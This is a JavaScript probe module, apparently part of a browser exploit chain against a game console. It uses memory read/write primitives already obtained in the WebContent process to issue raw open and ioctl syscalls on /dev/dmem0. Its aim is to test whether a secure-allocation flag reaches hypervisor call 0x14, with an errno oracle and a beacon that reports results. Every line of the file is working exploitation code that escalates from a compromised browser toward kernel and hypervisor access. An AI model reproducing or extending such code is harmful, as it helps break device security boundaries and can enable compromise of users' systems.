// probe251 — dmem secure-allocation gate (hypercall 0x14 reachability).
//
// /dev/dmem0 ioctl 0xc0308020: allocate a DMEM range with an extra flag word q5.
//   q5 = 0          -> ordinary allocation (control; must return 0)
//   q5 = 0x80000000 -> secure branch -> sceSblSvpMapPrdyTeeArea ->
//                      hc 0x14 (0x12, kva, size) + SecReg(3)
//
// Oracle:
//   ctrl ret 0, test ret 0   -> hypercall 0x14 succeeded from WebContent
//   ctrl ret 0, test errno 16 (EBUSY) -> hypercall attempted, SecReg failed
//   ctrl ret 0, test errno 22 (EINVAL) -> proc+0x588 & 4 gate closed
const P251_SYS_OPEN = 5;
const P251_SYS_IOCTL = 54;
const P251_O_RDWR = 2;
const P251_ALLOC = 0xc0308020;

globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;

let P251_path = 0, P251_ctrl = 0, P251_test = 0;

function P251_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P251_u64(addr) {
  const off = addr - native_context.stage.backing;
  return BigInt(stage_view.getUint32(off, true)) | (BigInt(stage_view.getUint32(off + 4, true)) << 32n);
}
function P251_prev(index) {
  const prev = globalThis.POC_PREV;
  if (!prev || prev[index] === null || prev[index] === undefined) return null;
  const signed = BigInt.asIntN(64, prev[index]);
  if (signed < 0n || signed > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  return Number(signed);
}
function P251_fill(buf, q0, q1, q2, q3, q4, q5) {
  write64(buf, q0); write64(buf + 8, q1); write64(buf + 0x10, q2);
  write64(buf + 0x18, q3); write64(buf + 0x20, q4); write64(buf + 0x28, q5);
}
function poc_prepare() {
  P251_path = P251_str('/dev/dmem0');
  P251_ctrl = malloc(0x30);
  P251_test = malloc(0x30);
  for (let i = 0; i < 0x30; i++) { write8(P251_ctrl + i, 0); write8(P251_test + i, 0); }
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [{ rax: P251_SYS_OPEN, address: T.syscall_wrapper, args: [P251_path, P251_O_RDWR], tag: 'open' }];
  }
  const fd = P251_prev(1);
  // hint, limit, size, align, type, flag
  P251_fill(P251_ctrl, 0, 0, 0x10000, 0x10000, 1, 0);
  P251_fill(P251_test, 0, 0, 0x10000, 0x10000, 1, 0x80000000);
  return [
    { rax: P251_SYS_IOCTL, address: T.syscall_wrapper, args: [fd === null ? -1 : fd, P251_ALLOC, P251_ctrl], tag: 'ctrl' },
    { rax: P251_SYS_IOCTL, address: T.syscall_wrapper, args: [fd === null ? -1 : fd, P251_ALLOC, P251_test], tag: 'test' },
    { address: T.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() { return globalThis.POC_ROUND + 1 >= 2; }
function poc_finish() {
  const base = native_context.stage.backing;
  const g = (off) => stage_view.getUint32(0xc000 + off, true);
  const ctrl_ret = g(1 * 8) | 0;
  const test_ret = g(2 * 8) | 0;
  const e_lo = g(3 * 8), e_hi = g(3 * 8 + 4);
  const e_ptr = e_hi * 4294967296 + e_lo;
  let e_val = -1;
  try { e_val = read_uint32(read_memory(e_ptr, 4, 'P251_ERRNO'), 0); } catch (ignore) {}
  beacon('P251', `ctrl_ret=${ctrl_ret}|test_ret=${test_ret}|ctrl_q0=0x${P251_u64(P251_ctrl).toString(16)}|test_q0=0x${P251_u64(P251_test).toString(16)}|errno=${e_val}`);
}
